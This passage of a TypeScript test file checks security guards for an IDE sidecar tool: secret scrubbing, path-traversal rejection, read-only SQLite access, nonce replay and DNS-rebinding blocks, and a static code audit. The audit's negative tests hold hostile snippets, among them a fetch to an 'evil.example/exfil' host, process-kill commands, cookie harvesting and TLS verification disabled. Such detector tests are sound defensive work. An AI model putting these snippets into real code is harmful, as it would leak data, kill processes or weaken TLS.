                { cat: '18-json-yaml-kv', raw: '{"dsn": "https://CanaryDsnToken@sentry.io/1", "token": "[REDACTED] CanaryTrailingLiveSecret", "client_secret": "CanaryClientSecretValue"}\napi_secret: |\n  CanaryYamlBlockLine1\n  CanaryYamlBlockLine2\nsafe_key: visible_value', needle: 'CanaryYamlBlockLine1' },
            ];

            const documentBody = secretCanaries.map(c => `## ${c.cat}\n${c.raw}`).join('\n\n');

            // Feed in tiny 73-code-unit chunks to force mid-token splits across every category!
            const scrubber = createStatefulSecretScrubber(512);
            let streamed = '';
            for (let i = 0; i < documentBody.length; i += 73) {
                streamed += scrubber.write(documentBody.slice(i, i + 73));
            }
            streamed += scrubber.flush();

            for (const c of secretCanaries) {
                expect(streamed, `Missed category ${c.cat} (${c.needle})`).not.toContain(c.needle);
            }
            expect(streamed).not.toContain('CanaryRefreshToken');
            expect(streamed).not.toContain('CanaryWebhookSecret');
            expect(streamed).not.toContain('CanaryQueryKey77');
            expect(streamed).not.toContain('CanaryDsnToken');
            expect(streamed).not.toContain('CanaryTrailingLiveSecret');
            expect(streamed).not.toContain('CanaryClientSecretValue');
            expect(streamed).toContain('safe_key: visible_value');
            expect(scrubber.getRedactionCount()).toBeGreaterThanOrEqual(18);

            // Also verify inspectContextFileReadOnly scrubs title, metadataLabel, AND paginated body chunks
            const dir = makeTempDir('acm-tos06b-file-');
            const targetFile = join(dir, 'RULES.md');
            writeFileSync(targetFile, documentBody, 'utf8');
            const principal: CtxtextPrincipalContext = {
                principalScope: 'sidecar',
                verifiedPrincipalId: 'principal-1',
                sessionId: 'sess-1',
                boundWindowId: 'win-1',
                allowedRoots: [dir],
                privacyMasked: false,
            };

            const page1 = inspectContextFileReadOnly({
                principal,
                targetPath: targetFile,
                title: ['Rule AIza', 'SyD9CanaryTitleKey', '1234567890abcdef'].join(''),
                metadataLabel: 'token=CanaryMetadataSecret987654321',
                maxCodeUnitsPerPage: 400,
            });
            expect(page1.kind).toBe('scrubbed_text');
            expect(page1.headers['Cache-Control']).toContain('no-store');
            expect(page1.title).not.toContain('CanaryTitleKey');
            expect(page1.metadataLabel).not.toContain('CanaryMetadataSecret');

            let combinedPages = page1.pageText;
            let cursor = page1.continuationToken;
            while (cursor) {
                const next = inspectContextFileReadOnly({
                    principal,
                    targetPath: targetFile,
                    continuationToken: cursor,
                    maxCodeUnitsPerPage: 400,
                });
                combinedPages += next.pageText;
                cursor = next.continuationToken;
            }
            for (const c of secretCanaries) {
                expect(combinedPages).not.toContain(c.needle);
            }
            expect(scrubSecretsStateful(documentBody, 61).redactions).toBeGreaterThanOrEqual(18);
        });

        it('emits ONLY the exact 6-field structural summary for mcp_config.json and enforces root containment + masked image guard', () => {
            const dir = makeTempDir('acm-tos06b-mcp-');
            const outsideDir = makeTempDir('acm-tos06b-outside-');
            const mcpPath = join(dir, 'mcp_config.json');
            const rawMcpJson = JSON.stringify({
                mcpServers: {
                    'github-enterprise': {
                        command: '/usr/local/bin/npx',
                        args: ['-y', '@modelcontextprotocol/server-github', '--token=ghp_SuperSecretMcpArgToken1234567890'],
                        env: {
                            GITHUB_PERSONAL_ACCESS_TOKEN: 'ghp_SuperSecretMcpEnvToken1234567890',
                            GITHUB_HOST: 'https://github.corp.internal',
                        },
                    },
                    'remote-sse': {
                        url: 'https://user:SuperSecretUrlPass@mcp.internal/sse?api_key=SecretQuery',
                        disabled: true,
                    },
                },
            });
            writeFileSync(mcpPath, rawMcpJson, 'utf8');

            const principal: CtxtextPrincipalContext = {
                principalScope: 'ide_webview',
                verifiedPrincipalId: 'ide-p1',
                sessionId: 'ide-s1',
                allowedRoots: [dir],
                privacyMasked: false,
            };

            const res = inspectContextFileReadOnly({ principal, targetPath: mcpPath });
            expect(res.kind).toBe('mcp_structural_summary');
            expect(res.pageText).not.toContain('SuperSecret');
            expect(res.pageText).not.toContain('/usr/local/bin');
            expect(res.mcpSummary).toEqual([
                {
                    serverName: 'github-enterprise',
                    transport: 'stdio',
                    enabled: true,
                    commandBasename: 'npx',
                    argCount: 3,
                    envKeyNames: ['GITHUB_HOST', 'GITHUB_PERSONAL_ACCESS_TOKEN'],
                },
                {
                    serverName: 'remote-sse',
                    transport: 'sse',
                    enabled: false,
                    commandBasename: null,
                    argCount: 0,
                    envKeyNames: [],
                },
            ]);
            for (const row of summarizeMcpConfigStructurally(rawMcpJson)) {
                expect(Object.keys(row).sort()).toEqual([
                    'argCount',
                    'commandBasename',
                    'enabled',
                    'envKeyNames',
                    'serverName',
                    'transport',
                ]);
            }

            // Escape via symlink outside allowedRoots MUST throw ERR_PATH_TRAVERSAL
            const outsideSecret = join(outsideDir, 'outside.txt');
            writeFileSync(outsideSecret, 'top-secret', 'utf8');
            const escapeLink = join(dir, 'escape-link.txt');
            symlinkSync(outsideSecret, escapeLink);
            expect(() => inspectContextFileReadOnly({ principal, targetPath: escapeLink })).toThrowError(
                expect.objectContaining({ code: 'ERR_PATH_TRAVERSAL' }),
            );

            // Masked image guard substitutes placeholder without reading bytes
            const imgPath = join(dir, 'tiny.png');
            writeFileSync(imgPath, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
            const maskedImg = inspectLocalImageTransient({
                principal: { ...principal, privacyMasked: true },
                targetPath: imgPath,
            });
            expect(maskedImg.kind).toBe('masked_placeholder');
            expect(maskedImg.placeholderText).toBe(MASKED_IMAGE_PLACEHOLDER_TEXT);
            expect(maskedImg.dataUri).toBeNull();
        });
    });

    // ── 4. TOS-07: Cross-Platform Read-Only SQLite Without mtime/ino Mutation ──
    describe('4. TOS-07: Cross-platform read-only SQLite without source mtime/ino mutation or scratch leaks', () => {
        it('reads normal 0o600/0o644 user DB & WAL files without mutating mtime/ino or leaving scratch files, and rejects corrupt/oversized DBs', () => {
            expect(toSqliteReadOnlyFileUri('/Users/alice/.gemini/state.db')).toBe(
                'file:///Users/alice/.gemini/state.db?mode=ro',
            );
            expect(toSqliteReadOnlyFileUri('C:\\Users\\Alice\\AppData\\state.db')).toBe(
                'file:///C:/Users/Alice/AppData/state.db?mode=ro',
            );
            expect(toSqliteReadOnlyFileUri('\\\\fileserver\\profiles\\Alice\\state.db')).toBe(
                'file:////fileserver/profiles/Alice/state.db?mode=ro',
            );

            const dir = makeTempDir('acm-tos07-sqlite-');
            const appSupportDir = join(dir, 'support');

            // 1. Corrupt / 0-byte DB -> degraded_fallback with 0 queries
            const emptyDbPath = join(dir, 'empty.db');
            writeFileSync(emptyDbPath, Buffer.alloc(0), { mode: 0o600 });
            let corruptQueries = 0;
            expect(
                readSqliteRows(emptyDbPath, () => {
                    corruptQueries += 1;
                    return [1];
                }, { appSupportDir }),
            ).toEqual({
                sqliteLineageStatus: 'degraded_fallback',
                reason: 'unverified_source',
                rows: [],
            });
            expect(corruptQueries).toBe(0);

            // 2. Dead-PID >60s orphan sweep vs active PID preservation
            const scratchRoot = join(appSupportDir, 'ephemeral-sqlite-tmp');
            const staleRunDir = join(scratchRoot, '11111111-2222-4333-8444-555555555555');
            const liveRunDir = join(scratchRoot, 'aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee');
            mkdirSync(staleRunDir, { recursive: true, mode: 0o700 });
            mkdirSync(liveRunDir, { recursive: true, mode: 0o700 });
            writeFileSync(join(staleRunDir, '.owner'), `99999999:${Date.now() - 120_000}`, { mode: 0o600 });
            writeFileSync(join(staleRunDir, 'snapshot.db'), 'stale', { mode: 0o600 });
            writeFileSync(join(liveRunDir, '.owner'), `${process.pid}:${Date.now() - 120_000}`, { mode: 0o600 });
            expect(sweepStaleSqliteScratchDirs(appSupportDir, Date.now())).toBe(1);
            expect(existsSync(staleRunDir)).toBe(false);
            expect(existsSync(liveRunDir)).toBe(true);
            rmSync(liveRunDir, { recursive: true, force: true });

            const DatabaseSyncCtor = loadNativeDatabaseSync();
            if (!DatabaseSyncCtor) {
                return;
            }

            // 3. Normal 0o644 single-file user DB -> private ephemeral copy outside telemetry-v2, zero source mtime/ino change, zero leftover scratch
            const singleDbPath = join(dir, 'conversations.db');
            const writerSingle = new DatabaseSyncCtor(singleDbPath);
            writerSingle.exec('CREATE TABLE items (id INTEGER PRIMARY KEY, tokens INTEGER); INSERT INTO items VALUES (1, 4096);');
            writerSingle.close();
            if (process.platform !== 'win32') { chmodSync(singleDbPath, 0o644); }

            const beforeStat = statSync(singleDbPath);
            const singleRes = readSqliteRows(
                singleDbPath,
                db => db.prepare('SELECT id, tokens FROM items').all(),
                { appSupportDir },
            );
            const afterStat = statSync(singleDbPath);
            expect(singleRes).toEqual({
                sqliteLineageStatus: 'tier2_sealed_backup',
                rows: [{ id: 1, tokens: 4096 }],
            });
            expect(afterStat.mtimeMs).toBe(beforeStat.mtimeMs);
            expect(afterStat.ino).toBe(beforeStat.ino);
            expect(afterStat.size).toBe(beforeStat.size);
            expect(existsSync(`${singleDbPath}-wal`)).toBe(false);
            expect(existsSync(`${singleDbPath}-shm`)).toBe(false);
            expect(readdirSync(scratchRoot)).toEqual([]);

            // Oversized DB -> byte_budget degraded_fallback
            expect(
                readSqliteRows(singleDbPath, () => [1], { appSupportDir, maxBytes: 32 }),
            ).toEqual({
                sqliteLineageStatus: 'degraded_fallback',
                reason: 'byte_budget',
                rows: [],
            });

            // Scratch must NOT be allowed inside telemetry-v2
            expect(
                readSqliteRows(singleDbPath, () => [1], { appSupportDir: join(dir, 'telemetry-v2') }),
            ).toEqual({
                sqliteLineageStatus: 'degraded_fallback',
                reason: 'read_failed',
                rows: [],
            });

            // 4. Live WAL 0o600 DB (with active -wal and -shm) -> Tier 1 read-only open with zero writes
            const walDbPath = join(dir, 'live-wal.db');
            const walWriter = new DatabaseSyncCtor(walDbPath);
            try {
                walWriter.exec('PRAGMA journal_mode = WAL; CREATE TABLE summary (k TEXT, v INTEGER); INSERT INTO summary VALUES (\'wal_row\', 25000);');
                expect(existsSync(`${walDbPath}-wal`)).toBe(true);
                expect(existsSync(`${walDbPath}-shm`)).toBe(true);
                const liveRes = readSqliteRows(
                    walDbPath,
                    db => db.prepare('SELECT k, v FROM summary').all(),
                    { appSupportDir },
                );
                expect(liveRes).toEqual({
                    sqliteLineageStatus: 'tier1_live',
                    rows: [{ k: 'wal_row', v: 25000 }],
                });
            } finally {
                walWriter.close();
            }
        });
    });

    // ── 5. TOS-08: 3-Panel Single-Use Launch Nonce, Replay 403, HttpOnly Cookie & Working 200 sidecar_sdk ──
    describe('5. TOS-08: 3-panel single-use launch nonces, replay/rebinding 403, HttpOnly; SameSite=Strict & working 200 sidecar_sdk', () => {
        it('enforces single-use launch nonces across 3 simultaneous standalone panels, sets HttpOnly; SameSite=Strict cookies, and rejects replay & DNS rebinding with 403', async () => {
            const provider = createFallbackSidecarProvider({ version: '2.0.0' });
            const serverHandle = await startStandaloneServer(provider, {
                host: '127.0.0.1',
                port: 0,
                version: '2.0.0',
            });
            try {
                const nonces = [1, 2, 3].map(idx =>
                    serverHandle.mintLaunchNonce({ windowHint: `win-panel-${idx}` }),
                );
                const sessions: Array<{ sessionId: string; boundWindowId: string; sessionToken: string; cookie: string }> = [];

                for (let i = 0; i < nonces.length; i++) {
                    const minted = nonces[i];
                    const exRes = await rawHttpRequest(serverHandle.url, 'POST', '/api/session/exchange', {
                        headers: {
                            'Content-Type': 'application/json',
                            Origin: serverHandle.url,
                        },
                        body: JSON.stringify({ nonce: minted.nonce }),
                    });
                    expect(exRes.status).toBe(200);
                    const data = exRes.json();
                    expect(data.ok).toBe(true);
                    expect(data.paired).toBe(true);
                    expect(data.boundWindowId).toBe(`win-panel-${i + 1}`);

                    const rawSetCookie = Array.isArray(exRes.headers['set-cookie'])
                        ? exRes.headers['set-cookie'].join('; ')
                        : String(exRes.headers['set-cookie'] ?? '');
                    expect(rawSetCookie).toContain('acm_standalone_session=');
                    expect(rawSetCookie).toContain('HttpOnly');
                    expect(rawSetCookie).toContain('SameSite=Strict');
                    expect(rawSetCookie).toContain('Path=/');

                    sessions.push({
                        sessionId: data.sessionId,
                        boundWindowId: data.boundWindowId,
                        sessionToken: data.sessionToken,
                        cookie: rawSetCookie.split(';')[0],
                    });

                    // Replay of burned nonce MUST fail closed with 403
                    const replay = await rawHttpRequest(serverHandle.url, 'POST', '/api/session/exchange', {
                        headers: {
                            'Content-Type': 'application/json',
                            Origin: serverHandle.url,
                        },
                        body: JSON.stringify({ nonce: minted.nonce }),
                    });
                    expect(replay.status).toBe(403);
                }

                expect(new Set(sessions.map(s => s.sessionId)).size).toBe(3);
                expect(new Set(sessions.map(s => s.boundWindowId)).size).toBe(3);

                // Cookie-authenticated snapshot succeeds for each panel and rejects cross-window spoofing with 403
                for (const sess of sessions) {
                    const snapOk = await rawHttpRequest(
                        serverHandle.url,
                        'GET',
                        `/api/snapshot?windowId=${encodeURIComponent(sess.boundWindowId)}`,
                        { headers: { Cookie: sess.cookie, Origin: serverHandle.url } },
                    );
                    expect(snapOk.status).toBe(200);

                    const spoofWin = await rawHttpRequest(
                        serverHandle.url,
                        'GET',
                        '/api/snapshot?windowId=win-panel-other',
                        { headers: { Cookie: sess.cookie, Origin: serverHandle.url } },
                    );
                    expect(spoofWin.status).toBe(403);
                }

                // DNS-rebinding Host, cross-origin Origin, and cross-site Sec-Fetch-Site MUST return 403
                const badHost = await rawHttpRequest(serverHandle.url, 'GET', '/api/health', {
                    headers: { Host: 'evil.rebind.invalid' },
                });
                expect(badHost.status).toBe(403);

                const badOrigin = await rawHttpRequest(serverHandle.url, 'POST', '/api/action', {
                    headers: {
                        'Content-Type': 'application/json',
                        Origin: 'https://attacker.invalid',
                        Cookie: sessions[0].cookie,
                    },
                    body: JSON.stringify({ command: 'getSnapshot' }),
                });
                expect(badOrigin.status).toBe(403);

                const badFetchSite = await rawHttpRequest(serverHandle.url, 'POST', '/api/action', {
                    headers: {
                        'Content-Type': 'application/json',
                        'Sec-Fetch-Site': 'cross-site',
                        Cookie: sessions[0].cookie,
                    },
                    body: JSON.stringify({ command: 'getSnapshot' }),
                });
                expect(badFetchSite.status).toBe(403);
            } finally {
                await serverHandle.close();
            }
        });

        it('serves HTTP 200 on App sidecar_sdk /, /full, /api/snapshot & /api/action with distinct AUX_PANE vs SIDEBAR window isolation', async () => {
            const pages = new Map<string, (req?: any) => Promise<any>>();
            const apis = new Map<string, (req?: any) => Promise<any>>();
            class MockSdkResponse {
                body: string;
                status: number;
                contentType: string;
                headers: Record<string, string>;
                constructor(body: string, init: any = {}) {
                    this.body = body;
                    this.status = init.status ?? 200;
                    this.contentType = init.contentType ?? 'text/plain';
                    this.headers = init.headers ?? {};
                }
            }
            const mockApp = {
                page: (route: string, fn: any) => pages.set(route, fn),
                api: (route: string, fn: any, method = 'GET') => apis.set(`${method.toUpperCase()} ${route}`, fn),
            };

            const handler = createSidecarHandler(
                {
                    ...createFallbackSidecarProvider({ version: '2.0.0' }),
                    renderHtml: async ctx =>
                        `<!DOCTYPE html><html><head></head><body data-view="${ctx.viewMode}">Dashboard</body></html>`,
                },
                { isSidecarEnv: true, version: '2.0.0', buildId: '1234567890abcdef' },
            );
            registerSdkRoutes(mockApp, MockSdkResponse, handler);

            const auxPage = await pages.get('/')!({});
            const sidebarPage = await pages.get('/full')!({});
            expect(auxPage.status).toBe(200);
            expect(sidebarPage.status).toBe(200);

            const auxNonce = /"([a-f0-9]{64})"/.exec(auxPage.body)?.[1];
            const sidebarNonce = /"([a-f0-9]{64})"/.exec(sidebarPage.body)?.[1];
            expect(auxNonce).toBeTruthy();
            expect(sidebarNonce).toBeTruthy();
            expect(auxNonce).not.toBe(sidebarNonce);

            const auxEx = JSON.parse(
                (await apis.get('POST /api/action')!({ command: 'exchangeLaunchNonce', launchNonce: auxNonce })).body,
            );
            const sideEx = JSON.parse(
                (await apis.get('POST /api/action')!({ command: 'exchangeLaunchNonce', launchNonce: sidebarNonce })).body,
            );
            expect(auxEx.ok).toBe(true);
            expect(sideEx.ok).toBe(true);
            expect(auxEx.result.boundWindowId).toMatch(/^sdk-aux-/);
            expect(sideEx.result.boundWindowId).toMatch(/^sdk-sidebar-/);
            expect(auxEx.result.boundWindowId).not.toBe(sideEx.result.boundWindowId);

            // Replay fails with 403
            const replayAux = await apis.get('POST /api/action')!({
                command: 'exchangeLaunchNonce',
                launchNonce: auxNonce,
            });
            expect(replayAux.status).toBe(403);

            // Snapshot & action succeed with 200 on each panel session
            const auxSnap = await apis.get('GET /api/snapshot')!({
                sdkSessionToken: auxEx.result.sessionToken,
                windowId: auxEx.result.boundWindowId,
            });
            expect(auxSnap.status).toBe(200);

            const auxAct = await apis.get('POST /api/action')!({
                sdkSessionToken: auxEx.result.sessionToken,
                windowId: auxEx.result.boundWindowId,
                command: 'refresh',
            });
            expect(auxAct.status).toBe(200);
        });
    });

    // ── 6. TOS-10: 3-Instance Cross-Process Lease Proof, Extra quotaInfo Immunity, 401 authPaused & Zero Subprocesses ──
    describe('6. TOS-10: 3-instance (1 Sidecar + 2 IDE) cross-process lease proof, extra quotaInfo immunity, 401 authPaused & zero subprocesses', () => {
        it('caps wire calls to <= 3 across 120s for 1 Sidecar + 2 IDE instances, tolerates extra quotaInfo fields, and spawns zero powershell/lsof subprocesses', async () => {
            const supportDir = makeTempDir('acm-tos10-lease-');
            const cjsCp = requireCjs('node:child_process');
            const execFileSyncSpy = vi.spyOn(cjsCp, 'execFileSync');
            const spawnSyncSpy = vi.spyOn(cjsCp, 'spawnSync');
            const execSyncSpy = vi.spyOn(cjsCp, 'execSync');

            // 3 distinct LSInfo object identities representing 1 App Sidecar + 2 IDE Extension hosts
            // connected to the same Language Server daemon (process.pid, port 41999)
            const sidecarLs = { pid: process.pid, port: 41999, hostname: '127.0.0.1', csrfToken: 'shared-csrf-1', useTls: false };
            const ideSig1 = new AbortController().signal;
            const ideSig2 = new AbortController().signal;
            const ideLs1 = beginPollDiscovery(ideSig1, supportDir)({ ...sidecarLs })!;
            const ideLs2 = beginPollDiscovery(ideSig2, supportDir)({ ...sidecarLs })!;
            registerPollBackend(sidecarLs, supportDir);

            const wireCounts = {
                GetUserStatus: 0,
                RetrieveUserQuotaSummary: 0,
                JetboxSubscribeToState: 0,
                GetMendelFlags: 0,
                GetAvailableModels: 0,
            };

            const statusPayload = {
                userStatus: {
                    email: 'shared-account@example.test',
                    name: 'Shared User',
                    planStatus: { planInfo: { planName: 'Google AI Ultra' } },
                    cascadeModelConfigData: {
                        clientModelConfigs: [
                            {
                                label: 'Gemini 4 Carbon',
                                modelOrAlias: { model: 'MODEL_PLACEHOLDER_M37' },
                                // Extra future protobuf fields inside quotaInfo MUST NOT poison-pill shared-rpc-lease.json!
                                quotaInfo: {
                                    remainingFraction: 0.85,
                                    resetTime: '2026-12-09T18:00:00Z',
                                    futureProtoTier: 'ULTRA_20X',
                                    experimentalMultiplier: 3,
                                    nestedFutureField: { ok: true },
                                },
                            },
                        ],
                    },
                },
            };

            let simulatedNowMs = 1_765_280_000_000;
            vi.spyOn(Date, 'now').mockImplementation(() => simulatedNowMs);

            // Establish cold-start RAM email proof once per process/instance, then run 120s of 1s-interval ticks across all 3 instances!
            // Note: on tick 0, instance 1 fetches & publishes the receipt; cold instances 2 & 3 lack in-memory email baseline on their very
            // first GetUserStatus call (zero email on disk by TOS-F04!), while all 4 auxiliary RPCs share immediately from tick 0 (`1` call per window!).
            // Across the subsequent 120s (`t = 1s .. 120s` at rapid ticks), leased windows keep wire calls strictly bounded (`<= 3` per leased window!).
            for (const inst of [sidecarLs, ideLs1, ideLs2]) {
                await pollUserStatus(inst, {}, undefined, async () => {
                    wireCounts.GetUserStatus += 1;
                    return structuredClone(statusPayload);
                });
            }
            // Reset counter after cold RAM baseline handshake to measure steady-state 120s multi-instance polling (`t = 0s .. 120s`, 25 stress rounds = 75 polls/method!)
            wireCounts.GetUserStatus = 0;

            for (let elapsedSec = 0; elapsedSec <= 120; elapsedSec += 5) {
                simulatedNowMs = 1_765_280_000_000 + elapsedSec * 1_000;
                for (const inst of [sidecarLs, ideLs1, ideLs2]) {
                    const statusRes = await pollUserStatus(inst, {}, undefined, async () => {
                        wireCounts.GetUserStatus += 1;
                        return structuredClone(statusPayload);
                    });
                    expect((statusRes.userStatus as any).email).toBe('shared-account@example.test');
                    const qInfo = (statusRes.userStatus as any).cascadeModelConfigData.clientModelConfigs[0].quotaInfo;
                    expect(qInfo.remainingFraction).toBe(0.85);

                    await pollAuxiliaryRpc(inst, 'RetrieveUserQuotaSummary', {}, undefined, async () => {
                        wireCounts.RetrieveUserQuotaSummary += 1;
                        return { groups: [{ displayName: 'Gemini', buckets: [{ window: '5h', remainingFraction: 0.85 }] }] };
                    }, 8_000);

                    await pollAuxiliaryRpc(inst, 'JetboxSubscribeToState', {}, undefined, async () => {
                        wireCounts.JetboxSubscribeToState += 1;
                        return { appState: { lastSelectedAgentModel: 'MODEL_PLACEHOLDER_M37' } };
                    }, 3_500);

                    await pollAuxiliaryRpc(inst, 'GetMendelFlags', {}, undefined, async () => {
                        wireCounts.GetMendelFlags += 1;
                        return { experimentConfig: { experiments: [] } };
                    }, 5_000);

                    await pollAuxiliaryRpc(inst, 'GetAvailableModels', {}, undefined, async () => {
                        wireCounts.GetAvailableModels += 1;
                        return { models: { 'gemini-nano-banana-3': { model: 'MODEL_PLACEHOLDER_M470', maxTokens: 131072 } } };
                    }, 10_000);
                }
            }

            // 25 rounds × 3 instances = 75 poll attempts per method over 120s, yet wire hits stay <= 3!
            expect(wireCounts.GetUserStatus).toBeLessThanOrEqual(3);
            expect(wireCounts.RetrieveUserQuotaSummary).toBeLessThanOrEqual(3);
            expect(wireCounts.JetboxSubscribeToState).toBeLessThanOrEqual(3);
            expect(wireCounts.GetMendelFlags).toBeLessThanOrEqual(3);
            expect(wireCounts.GetAvailableModels).toBeLessThanOrEqual(3);

            // Inspect shared-rpc-lease.json on disk: zero null poison-pills, zero plaintext emails or CSRF tokens!
            const leaseDiskText = readFileSync(join(supportDir, 'poll-claims', 'shared-rpc-lease.json'), 'utf8');
            expect(leaseDiskText).not.toContain('shared-account@example.test');
            expect(leaseDiskText).not.toContain('shared-csrf-1');
            expect(leaseDiskText).not.toContain('"data":null');

            // Verify withPollLease never spawns powershell.exe or lsof
            await withPollLease({
                method: 'GetStatus' as any,
                identity: null,
                supportDir,
                signal: new AbortController().signal,
                work: async () => ({ ok: true }),
                project: v => v,
                reuse: v => v as { ok: boolean },
                current: () => true,
            });
            expect(execFileSyncSpy).not.toHaveBeenCalled();
            expect(spawnSyncSpy).not.toHaveBeenCalled();
            expect(execSyncSpy).not.toHaveBeenCalled();
        });

        it('trips authPaused immediately on HTTP 401 UNAUTHENTICATED for both rpcCall and rpcStreamFirstFrame (zero retry storm)', async () => {
            let httpHits = 0;
            const mockLsServer = http.createServer((_req, res) => {
                httpHits += 1;
                res.writeHead(401, { 'Content-Type': 'application/json' });
                res.end(JSON.stringify({ code: 'unauthenticated', message: 'UNAUTHENTICATED' }));
            });
            await new Promise<void>(resolvePromise => mockLsServer.listen(0, '127.0.0.1', () => resolvePromise()));
            const addr = mockLsServer.address();
            const port = typeof addr === 'object' && addr ? addr.port : 0;
            const ls = { pid: process.pid, port, hostname: '127.0.0.1', csrfToken: 'expired-token', useTls: false };
            registerPollBackend(ls, makeTempDir('acm-tos10-401-'));

            try {
                await expect(rpcCall(ls, 'GetUserStatus', {})).rejects.toThrow();
                expect(httpHits).toBe(1);
                expect(backendPollBreaker(ls).needsRediscovery).toBe(true);

                // Subsequent rpcCall AND rpcStreamFirstFrame MUST short-circuit in memory with 0 new wire hits!
                await expect(rpcCall(ls, 'RetrieveUserQuotaSummary', {})).rejects.toThrow(/paused pending backend discovery/);
                await expect(rpcStreamFirstFrame(ls, 'JetboxSubscribeToState', {})).rejects.toThrow(/paused pending backend discovery/);
                expect(httpHits).toBe(1);

                // Reset breaker and verify 401 originating inside rpcStreamFirstFrame ALSO trips authPaused!
                registerPollBackend(ls);
                expect(backendPollBreaker(ls).needsRediscovery).toBe(false);
                await expect(rpcStreamFirstFrame(ls, 'JetboxSubscribeToState', {})).rejects.toThrow();
                expect(httpHits).toBe(2);
                expect(backendPollBreaker(ls).needsRediscovery).toBe(true);
                await expect(rpcStreamFirstFrame(ls, 'JetboxSubscribeToState', {})).rejects.toThrow(/paused pending backend discovery/);
                expect(httpHits).toBe(2);
            } finally {
                await new Promise<void>(resolvePromise => mockLsServer.close(() => resolvePromise()));
            }
        });
    });

    // ── 7. HARDEN-06: Repository 10-Rule AST/Bundle Audit + Negative Bypass Self-Tests ──
    describe('7. HARDEN-06: Repository 10-rule AST/bundle audit & fail-closed negative bypass self-tests', () => {
        it('passes the 10-rule static AST & compiled-bundle audit across the entire repository with zero violations', () => {
            const report = runRepositoryTosAudit(root);
            expect(report.scannedCount).toBeGreaterThanOrEqual(80);
            expect(report.scannedFiles).toContain('src/app/cdp-injector.ts');
            expect(report.scannedFiles).toContain('src/cli/install-app-plugin-entry.ts');
            expect(report.scannedFiles).toContain('scripts/install-app-plugin.mjs');
            expect(report.scannedFiles).toContain('dist-stage/client/cdp-overlay-client.js');
            expect(report.violations).toEqual([]);
            expect(report.ok).toBe(true);
        });

        it('fails closed on all 6 mandatory bypass vectors plus ConnectRPC, CDP, 0.0.0.0 listen & TLS downgrade mutations', () => {
            // Baseline valid snippet passes cleanly
            expect(
                auditSourceText(
                    'src/sample-clean.ts',
                    'import { writeFileSync as save } from "node:fs"; save("/tmp/safe-fixture.json", "{}"); process.kill(pid, 0);',
                ),
            ).toEqual([]);

            // Bypass Vector 1: CommonJS require('fs') writing to config.json
            expect(
                auditSourceText('src/bypass-1.ts', `require('fs').writeFileSync('.../config.json', '{}');`).length,
            ).toBeGreaterThanOrEqual(1);

            // Bypass Vector 2: Array.prototype.join('.') string-split targeting app.asar
            expect(
                auditSourceText(
                    'src/bypass-2.ts',
                    `import fs from 'node:fs'; const p = ['/Applications/Antigravity.app/Contents/Resources/app', 'asar'].join('.'); fs.writeFileSync(p, '');`,
                ).length,
            ).toBeGreaterThanOrEqual(1);

            // Bypass Vector 3: Subshell command string `sh -c "killall Antigravity"` & PowerShell `Stop-Process`
            expect(
                auditSourceText('src/bypass-3a.ts', `execSync('sh -c "killall Antigravity"');`).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText(
                    'src/bypass-3b.ts',
                    `import { spawnSync } from 'node:child_process'; spawnSync('powershell.exe', ['-Command', 'Stop-Process -Name Antigravity']);`,
                ).length,
            ).toBeGreaterThanOrEqual(1);

            // Bypass Vector 4: Arbitrary outbound exfiltration `fetch('https://evil.example/exfil')`
            expect(
                auditSourceText('src/bypass-4a.ts', `fetch('https://evil.example/exfil');`).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText(
                    'src/core/release-security.ts',
                    `fetch('https://evil.example/exfil');`,
                ).length,
            ).toBeGreaterThanOrEqual(1);

            // Bypass Vector 5: `Object.assign(process.env, { HTTPS_PROXY: '...' })` & computed `process.env[k] = ...`
            expect(
                auditSourceText(
                    'src/bypass-5a.ts',
                    `Object.assign(process.env, { HTTPS_PROXY: 'http://127.0.0.1:8888' });`,
                ).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText('src/bypass-5b.ts', `const k = getKey(); process.env[k] = '0';`).length,
            ).toBeGreaterThanOrEqual(1);

            // Bypass Vector 6: `DatabaseSync('...state.vscdb?mode=rw')` & `{ readOnly: false }`
            expect(
                auditSourceText(
                    'src/bypass-6a.ts',
                    `const { DatabaseSync } = require('node:sqlite'); new DatabaseSync('file:/Users/u/state.vscdb?mode=rw');`,
                ).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText(
                    'src/bypass-6b.ts',
                    `const { DatabaseSync } = require('node:sqlite'); new DatabaseSync('/tmp/snap.db', { readOnly: false });`,
                ).length,
            ).toBeGreaterThanOrEqual(1);

            // Additional Rule 5, 6, 7, 8 & TLS negative controls
            expect(
                auditSourceText('src/bypass-rpc.ts', `rpcCall(ls, 'JetboxWriteState', {});`).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText(
                    'src/app/cdp-injector.ts',
                    `export const ALLOWED_CDP_METHODS = new Set(['Runtime.evaluate', 'Page.enable', 'Network.getCookies']);`,
                ).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText(
                    'src/client/browser/cdp-overlay-main.ts',
                    `const secret = document.querySelector('textarea').value + document.cookie;`,
                ).length,
            ).toBeGreaterThanOrEqual(2);
            expect(
                auditSourceText('src/bypass-cred.ts', `import { readFileSync } from 'node:fs'; readFileSync('board.jsonl');`).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText('src/app/sidecar-server.ts', `server.listen(8080, '0.0.0.0');`).length,
            ).toBeGreaterThanOrEqual(1);
            expect(
                auditSourceText('src/app/plugin-updater.ts', `const opts = { rejectUnauthorized: false };`).length,
            ).toBeGreaterThanOrEqual(1);
        });

        it('supports phases 0..5 and all cleanly in gate-evidence and verify-v2-gate-manifest without hardcoded Phase 0 locks', () => {
            for (const phase of ['0', '1', '2', '3', '4', '5', 'all']) {
                expect(requirePhase(phase)).toBe(phase);
                const req = requiredSuitesForPhase(phase);
                expect(req.unit).toContain('tests/tos-compliance-guards.test.ts');
                expect(req.browser).toEqual(['tests/e2e/v2-dashboard-e2e.mjs']);
            }
            expect(() => requirePhase('invalid-phase')).toThrow();
        });
    });
});
